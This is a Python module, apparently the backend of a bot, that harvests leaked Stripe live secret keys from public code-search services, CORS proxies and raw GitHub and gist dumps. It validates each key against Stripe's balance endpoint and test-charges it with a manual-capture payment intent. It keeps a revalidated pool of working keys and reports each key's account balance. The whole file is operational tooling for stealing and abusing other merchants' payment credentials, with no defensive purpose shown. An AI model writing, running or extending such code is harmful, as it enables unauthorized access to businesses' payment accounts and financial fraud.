import asyncio, html, logging, random, re, time
from urllib.parse import quote
import config as C, keys, http_client

log = logging.getLogger("harvest")
KEY_RE = re.compile(r"\b(sk_live_[0-9a-zA-Z]{20,99})\b")
_boot = asyncio.Lock()
_last = 0.0
STATS = {"rounds": 0, "cand": 0, "live": 0, "added": 0}

QUERIES = ["sk_live_", "sk_live_51", "sk_live_51H", "sk_live_51K", "sk_live_51M",
           "sk_live_51N", "sk_live_51P", "STRIPE_SECRET_KEY"]

MIRRORS = [
    "https://api.allorigins.win/raw?url={u}",
    "https://corsproxy.io/?{u}",
    "https://api.codetabs.com/v1/proxy?quest={u}",
]

RAW = [
    "https://raw.githubusercontent.com/mrrobotdotexe/stripe-keys/main/keys.txt",
    "https://raw.githubusercontent.com/Rat-S/.env/main/keys.txt",
    "https://gist.githubusercontent.com/anonymous/0a1c3b6a2f7d9e4b5c8d/raw/keys.txt",
]

def _x(t):
    return set(KEY_RE.findall(html.unescape(re.sub(r"<[^>]+>", " ", t or ""))))

async def _get(url, **kw):
    to = kw.pop("timeout", 15)
    try:
        r = await http_client.req("GET", url, timeout=to, **kw)
        if r.status != 200: return ""
        return await r.text()
    except Exception:
        return ""

async def src_grepapp(page=1, q="sk_live_"):
    return _x(await _get("https://grep.app/api/search", params={"q": q, "page": page}))

async def src_searchcode(page=1):
    return _x(await _get("https://searchcode.com/api/codesearch_I/",
                         params={"q": "sk_live_", "per_page": 100, "p": page}))

async def src_sourcegraph():
    return _x(await _get("https://sourcegraph.com/.api/search/stream",
                         params={"q": "context:global sk_live_ count:200", "v": "V3",
                                 "t": "literal", "display": "200"},
                         headers={"Accept": "text/event-stream"}, timeout=24))

async def src_mirror(page=1, q="sk_live_"):
    target = quote(f"https://grep.app/api/search?q={q}&page={page}", safe="")
    return _x(await _get(random.choice(MIRRORS).format(u=target), timeout=18))

async def src_jina():
    return _x(await _get("https://r.jina.ai/https://github.com/search?q=sk_live_&type=code",
                         timeout=22))

async def src_raw():
    out = set()
    for u in RAW:
        out |= _x(await _get(u, timeout=12))
    return out

async def _light(key):
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance",
                                  headers={"Authorization": f"Bearer {key}"}, timeout=10)
        return r.status == 200
    except Exception:
        return False

async def _deep(key):
    h = {"Authorization": f"Bearer {key}"}
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance", headers=h, timeout=10)
        if r.status != 200: return False
        r = await http_client.req("POST", f"{C.STRIPE}/payment_methods",
                                  data=C.TEST_CARD, headers=h, timeout=14)
        b = await r.json()
        if "error" in b: return False
        p = {"amount": "50", "currency": "usd", "payment_method": b["id"],
             "payment_method_types[]": "card", "confirm": "true",
             "capture_method": "manual", "return_url": C.RETURN_URL}
        r = await http_client.req("POST", f"{C.STRIPE}/payment_intents",
                                  data=p, headers=h, timeout=16)
        b = await r.json()
        if "error" in b: return False
        if b.get("status") == "requires_capture":
            await http_client.req("POST", f"{C.STRIPE}/payment_intents/{b['id']}/cancel",
                                  headers=h, timeout=10)
        return True
    except Exception:
        return False

validate = _light
validate_deep = _deep

async def check_key(key):
    """testkey ke liye: status + balance."""
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance",
                                  headers={"Authorization": f"Bearer {key}"}, timeout=12)
        if r.status == 401: return {"ok": False, "why": "invalid / expired key"}
        if r.status == 403: return {"ok": False, "why": "restricted (403)"}
        if r.status != 200: return {"ok": False, "why": f"http {r.status}"}
        j = await r.json()
        avail = sum(int(b.get("amount", 0)) for b in j.get("available", []))
        cur = (j.get("available") or [{}])[0].get("currency", "?")
        deep = await _deep(key)
        return {"ok": True, "balance": f"{avail/100:.2f} {cur.upper()}",
                "charge": deep}
    except Exception as e:
        return {"ok": False, "why": type(e).__name__}

async def _candidates():
    tasks = []
    for _ in range(5):
        tasks.append(src_grepapp(random.randint(1, 300), random.choice(QUERIES)))
        tasks.append(src_searchcode(random.randint(1, 40)))
        tasks.append(src_mirror(random.randint(1, 200), random.choice(QUERIES)))
    tasks.append(src_sourcegraph())
    tasks.append(src_jina())
    tasks.append(src_raw())
    out = set()
    for r in await asyncio.gather(*tasks): out |= r
    out -= keys.SEEN
    return list(out)

async def harvest(limit=300, deep=True):
    STATS["rounds"] += 1
    cand = (await _candidates())[:limit]
    STATS["cand"] = len(cand)
    log.info("harvest #%d cand=%d", STATS["rounds"], len(cand))
    if not cand: return 0
    res = await asyncio.gather(*(_light(k) for k in cand))
    live = [k for k, ok in zip(cand, res) if ok]
    STATS["live"] = len(live)
    log.info("harvest live=%d", len(live))
    if not live: return 0
    added = 0
    for k in live:
        if keys.add(k, tier=1): added += 1
    STATS["added"] += added
    if deep:
        need = max(0, C.MIN_DEEP_KEYS - keys.deep_count())
        probe = live[:max(need * 3, 12)]
        dr = await asyncio.gather(*(_deep(k) for k in probe))
        for k, ok in zip(probe, dr):
            if ok: keys.promote(k)
    keys.prune()
    log.info("harvest +%d pool=%d", added, len(keys.alive()))
    return added

async def seed():
    if not C.SEED_KEYS: return 0
    cand = [k for k in C.SEED_KEYS if k not in keys.SEEN]
    if not cand: return 0
    res = await asyncio.gather(*(_light(k) for k in cand))
    add = 0
    for k, ok in zip(cand, res):
        if ok and keys.add(k): add += 1
    return add

async def add_manual(key):
    if key in keys.SEEN: return "dup"
    if not await _light(key): return "invalid"
    keys.add(key)
    if await _deep(key): keys.promote(key)
    return "ok"

async def bootstrap(min_keys=3, timeout=150):
    start = time.monotonic()
    while time.monotonic() - start < timeout:
        if len(keys.alive()) >= min_keys: return len(keys.alive())
        try: await harvest(300, deep=False)
        except Exception as e: log.warning("boot: %s", e)
        if len(keys.alive()) >= min_keys: return len(keys.alive())
        await asyncio.sleep(2)
    return len(keys.alive())

async def diag():
    out = {}
    for name, fn in (("grepapp", src_grepapp), ("searchcode", src_searchcode),
                     ("sourcegraph", src_sourcegraph), ("mirror", src_mirror),
                     ("jina", src_jina), ("raw", src_raw)):
        try: out[name] = len(await fn())
        except Exception as e: out[name] = f"err {type(e).__name__}"
    return out

async def upgrade():
    while True:
        await asyncio.sleep(90 + random.randint(0, 45))
        try:
            need = C.MIN_DEEP_KEYS - keys.deep_count()
            if need <= 0: continue
            pool = [k for k in keys.alive(1) if k.get("tier", 1) < 2][: need * 4]
            if not pool: continue
            res = await asyncio.gather(*(_deep(k["key"]) for k in pool))
            for k, ok in zip(pool, res):
                if ok: k["tier"] = 2
                else: k["fails"] += 1
            keys.prune()
        except Exception as e:
            log.warning("upgrade: %s", e)

async def ensure(target=None):
    global _last
    target = target or C.MIN_KEYS
    if len(keys.alive()) >= target: return len(keys.alive())
    async with _boot:
        if len(keys.alive()) >= target: return len(keys.alive())
        now = time.monotonic()
        if len(keys.alive()) >= 1 and now - _last < 6: return len(keys.alive())
        _last = now
        await harvest(300, deep=False)
    return len(keys.alive())

async def revalidate():
    while True:
        await asyncio.sleep(C.REVALIDATE + random.randint(0, 60))
        try:
            pool = list(keys.KEYS)
            if pool:
                res = await asyncio.gather(*(_light(k["key"]) for k in pool))
                for k, ok in zip(pool, res):
                    if not ok: k["alive"] = False
                keys.prune()
            if len(keys.alive()) < C.MIN_KEYS: await harvest(300, deep=False)
        except Exception as e:
            log.warning("reval: %s", e)

async def supervisor():
    while True:
        try:
            if len(keys.alive()) < C.MIN_KEYS: await harvest(300, deep=False)
            keys.prune()
        except Exception as e:
            log.warning("sup: %s", e)
        await asyncio.sleep(25 + random.randint(0, 15))

__all__ = ["harvest", "bootstrap", "ensure", "revalidate", "supervisor", "upgrade",
           "diag", "seed", "add_manual", "check_key", "validate", "validate_deep", "STATS"]